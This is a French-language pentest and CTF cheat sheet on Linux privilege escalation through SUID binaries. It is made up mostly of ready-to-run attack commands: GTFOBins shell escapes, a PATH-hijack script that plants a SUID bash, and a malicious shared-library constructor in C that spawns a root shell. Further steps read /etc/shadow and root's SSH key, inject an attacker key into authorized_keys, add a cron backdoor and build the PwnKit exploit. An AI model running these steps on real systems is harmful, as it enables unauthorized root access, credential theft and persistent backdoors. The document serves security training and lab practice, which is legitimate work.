# SUID (Set-User-ID) — Linux PrivEsc

> Un binaire SUID s'exécute avec les privilèges de son **propriétaire** (souvent `root`), pas de l'utilisateur qui le lance. C'est un vecteur classique en CTF/pentest et l'un des premiers réflexes après `sudo -l`.

---

## 1. Comprendre le bit SUID

```bash
ls -la /usr/bin/passwd
# -rwsr-xr-x 1 root root ... /usr/bin/passwd
#        ^  le 's' remplace 'x' pour l'utilisateur propriétaire
```

| Bit | Valeur | Rôle |
|---|---|---|
| SUID | `u+s` / `4000` | Exécution avec l'UID du propriétaire |
| SGID | `g+s` / `2000` | Exécution avec le GID du groupe |
| Sticky | `t` / `1000` | `/tmp` : seul le propriétaire peut supprimer son fichier |

**Important** : une fois le binaire lancé, ton process a un **euid = 0** (effectif), même si ton `uid` réel reste 1000. Les shells modernes (`bash`, `sh`) droppent souvent cet euid : utilise **`-p`** (`bash -p`, `sh -p`) pour préserver l'euid.

```bash
id
# uid=1000(user) gid=1000(user) euid=0(root) groups=1000(user)
```

---

## 2. Énumération

```bash
# Tous les SUID
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null

# SUID appartenant à root uniquement
find / -uid 0 -perm -4000 -type f 2>/dev/null

# Avec détails (owner, taille, date)
find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null

# Version rapide avec linpeas
linpeas.sh | grep -A20 -i "suid"
```

SUID **souvent légitimes** : `passwd`, `sudo`, `su`, `mount`, `umount`, `pkexec`, `newgrp`, `chsh`, `chfn`, `login`, `gpasswd`.  
SUID **intéressants / suspects** : `find`, `vim`, `nmap`, `python*`, `bash`, `cp`, `tar`, `less`, `more`, `env`, `awk`, `busybox`, `openssl`, `xxd`, tout binaire custom dans `/opt`, `/usr/local/bin`, `/home`, `/srv`.

> Méthode : compare avec une baseline de distro propre. Ce qui sort du lot est à analyser en priorité.

---

## 3. Schéma général

```
SUID trouvé (owner root, -rwsr-xr-x)
        │
        ├─ Binaire standard connu ──────────> GTFOBins (+suid) => shell root
        ├─ Binaire custom / inconnu ────────> strings/ltrace/strace
        │      ├─ commande relative ("cp") ──────────> PATH hijack
        │      ├─ .so chargée depuis writable ───────> shared object hijack
        │      ├─ RPATH/RUNPATH writable ────────────> .so hijack
        │      ├─ fichier contrôlable lu/écrit ──────> abuse logique
        │      └─ buffer overflow ───────────────────> exploit binaire
        └─ Binaire connu mais vulnérable ────> CVE (ex: pkexec/PwnKit)
```

---

## 4. Cas A — SUID connu : GTFOBins

Référence : https://gtfobins.github.io/#+suid

### Payloads réels (à adapter au binaire présent)

```bash
# find
find . -exec /bin/sh -p \; -quit

# vim / view
vim -c ':!/bin/sh -p'
vim -c ':py3 import os; os.execl("/bin/sh","sh","-pc","reset; exec sh -p")'

# less / more / man
less /etc/hosts
!/bin/sh

# bash / sh (si SUID, rare mais vu en labs)
./bash -p
./sh -p

# python / perl / ruby / node / php
python3 -c 'import os; os.execl("/bin/sh","sh","-p")'
perl -e 'exec "/bin/sh";'
ruby -e 'exec "/bin/sh"'
node -e 'require("child_process").spawn("/bin/sh",["-p"],{stdio:[0,1,2]})'
php -r "system('/bin/sh');"

# busybox
busybox sh -p
./busybox --install /tmp/bin && /tmp/bin/sh -p

# env
env /bin/sh -p

# awk
awk 'BEGIN {system("/bin/sh")}'

# base64 (lecture arbitraire)
base64 /etc/shadow | base64 -d
base64 /root/root.txt | base64 -d
base64 /root/.ssh/id_rsa | base64 -d

# cp (écriture arbitraire)
openssl passwd -1 -salt pwn password123
# puis copier un /etc/passwd modifié par-dessus
cp /tmp/passwd /etc/passwd
su hacker

# xxd (lecture/écriture)
xxd /etc/shadow
echo "..." | xxd -r > /etc/passwd

# openssl (lecture fichier)
openssl enc -in /etc/shadow -out /tmp/shadow.enc
openssl enc -d -in /tmp/shadow.enc -out /tmp/shadow.txt
cat /tmp/shadow.txt

# tar (lecture/écriture arbitraire)
tar -cf /tmp/shadow.tar /etc/shadow
tar -xf /tmp/shadow.tar -C /tmp
```

**Règle** : cherche le binaire sur GTFOBins → section **SUID** → copie la commande exacte → teste. Vérifie toujours `id` après pour confirmer l'euid.

---

## 5. Cas B — SUID custom : PATH hijack (très fréquent)

Le binaire appelle une commande **sans chemin absolu**.

```bash
$ ls -la /usr/local/bin/backup
-rwsr-xr-x 1 root root 16784 Apr 10  /usr/local/bin/backup

$ strings /usr/local/bin/backup
...
system("tar -czf /tmp/backup.tar.gz /var/www/html")
...
```

Le shell résout `tar` via `$PATH` : si tu contrôles le premier dossier du PATH, tu contrôles l'exécution.

### Exploitation

```bash
cd /tmp
cat > tar << 'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
SH
chmod +x tar
export PATH=/tmp:$PATH
/usr/local/bin/backup
ls -la /tmp/rootbash
/tmp/rootbash -p
```

Variantes : `service`, `ps`, `date`, `curl`, `python`, `cp`, `mv`.  
Pour identifier la commande exacte :

```bash
strings /usr/local/bin/backup | grep -Ei "system|exec|popen|sh -c"
ltrace /usr/local/bin/backup 2>&1 | head
```

---

## 6. Cas C — SUID custom : shared object (.so) hijack

### Détection

```bash
strace -f /usr/local/bin/suidprog 2>&1 | grep -iE "open|access|no such file|ENOENT"
ltrace /usr/local/bin/suidprog 2>&1 | head
ldd /usr/local/bin/suidprog
readelf -d /usr/local/bin/suidprog | grep -E "NEEDED|RPATH|RUNPATH"
```

Signaux typiques :
```
openat(..., "/usr/local/lib/libcustom.so", O_RDONLY) = -1 ENOENT
RPATH                /home/user/lib
RUNPATH              /opt/app/lib   (writable)
```

### Exploitation

```c
// /tmp/libcustom.c
#include <stdlib.h>
#include <unistd.h>

static void inject(void) __attribute__((constructor));
void inject(void) {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
```

```bash
gcc -shared -fPIC -o /path/writable/libcustom.so /tmp/libcustom.c
/usr/local/bin/suidprog
```

---

## 7. Cas D — SUID + lecture / écriture arbitraire

Certains SUID ne donnent pas de shell direct, mais te laissent lire ou écraser des fichiers sensibles.

### Lecture
```bash
base64 /etc/shadow | base64 -d
base64 /root/.ssh/id_rsa | base64 -d
cp /etc/shadow /tmp/shadow && cat /tmp/shadow
tar -cf /tmp/root.tar /root && tar -xf /tmp/root.tar -C /tmp
```

### Écriture
```bash
# Ajouter un compte root dans /etc/passwd
openssl passwd -1 -salt x password123
# ligne: hacker:$1$x$HASH:0:0::/root:/bin/bash

# Écraser authorized_keys de root
echo "ssh-ed25519 AAAA... attacker" > /root/.ssh/authorized_keys
ssh root@localhost

# Écraser un script exécuté par root via cron
echo 'cp /bin/bash /tmp/rb && chmod +s /tmp/rb' >> /etc/cron.d/pwn
```

---

## 8. Cas E — SUID sur interpréteurs / binaires surprenants

Toujours vérifier GTFOBins, même pour des outils qui semblent anodins :

| Binaire | Abus typique |
|---|---|
| `aria2c`, `curl`, `wget` | download/upload/overwrite |
| `taskset`, `time`, `timeout` | exécution de commande arbitraire |
| `xxd`, `base64`, `openssl` | lecture/écriture de fichiers |
| `docker` (rare SUID) | montage du host |
| `pkexec` | CVE PwnKit (CVE-2021-4034) |

Exemple PwnKit (si `pkexec` SUID et non patché) :
```bash
git clone https://github.com/berdav/CVE-2021-4034.git
cd CVE-2021-4034 && make
./cve-2021-4034
id
```

---

## 9. Cas F — Analyse d'un binaire custom (workflow)

```bash
file /usr/local/bin/weird
ls -la /usr/local/bin/weird
strings -n 6 /usr/local/bin/weird
strings /usr/local/bin/weird | grep -Ei "system|exec|popen|/bin|passwd|tmp|home|lib"
ltrace /usr/local/bin/weird
strace -f /usr/local/bin/weird
ldd /usr/local/bin/weird
readelf -d /usr/local/bin/weird | grep -E "RPATH|RUNPATH|NEEDED"
objdump -R /usr/local/bin/weird
```

À chercher :
- `system("...")` avec commande non absolue → PATH hijack
- `fopen("/tmp/...")` sur chemin prévisible → symlink/race
- lecture de config depuis un dossier writable → hijack
- appels `setuid()`/`seteuid()` mal placés
- chargement de `.so` absent/writable → SO hijack

Si ça reste opaque : radare2/Ghidra (`r2 -A`, `afl`, `pdf @ main`).

---

## 10. Cas réels / plateformes

| Machine / Room | Pattern |
|---|---|
| **HTB Lame** (retired) | `nmap` SUID ancien, mode interactif `!sh` |
| **HTB/THM multiples** | SUID custom appelant `cp`/`tar`/`ps` sans absolu |
| **THM Linux PrivEsc** | exercices `base64`, `find`, SUID standards |
| **PG Practice / OffSec labs** | binaire custom dans `/opt` ou `/usr/local/bin` avec commande relative |

---

## 11. Outils utiles

| Outil | Usage |
|---|---|
| `find / -perm -4000` | énumération de base |
| `linpeas.sh` | met en évidence les SUID suspects |
| `strings` / `ltrace` / `strace` | comprendre un binaire custom |
| `ldd` / `readelf` | repérer `.so` et RPATH |
| `GTFOBins` | payload exact du binaire connu |

---

## 12. Erreurs fréquentes (anti-patterns)

- Oublier `-p` sur `bash`/`sh` → l'euid root est droppé.
- Ne tester que les SUID "standards" et ignorer les binaires custom.
- Lancer un GTFOBins sans vérifier la version/les options du binaire.
- Ne pas regarder le propriétaire : un SUID appartenant à un user non-root peut suffire pour pivoter.
- Oublier de confirmer avec `id` après l'exploit.
- Confondre SUID et SGID.

---

## 13. Checklist

```text
[ ] find / -perm -4000 -type f -exec ls -la {} \; 2>/dev/null
[ ] Comparer avec une baseline / linpeas (SUID suspects)
[ ] GTFOBins (+suid) pour chaque binaire connu
[ ] Binaires custom: strings/ltrace/strace/ldd/readelf
[ ] Commande relative ? -> PATH hijack
[ ] .so manquante / RPATH writable ? -> SO hijack
[ ] Lecture/écriture arbitraire possible ?
[ ] Toujours tester avec /bin/sh -p et confirmer `id`
[ ] Documenter le chemin d'exploit + preuve
```

---

## Références
- https://gtfobins.github.io/#+suid
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#suid
- https://man7.org/linux/man-pages/man2/setuid.2.html
- https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt
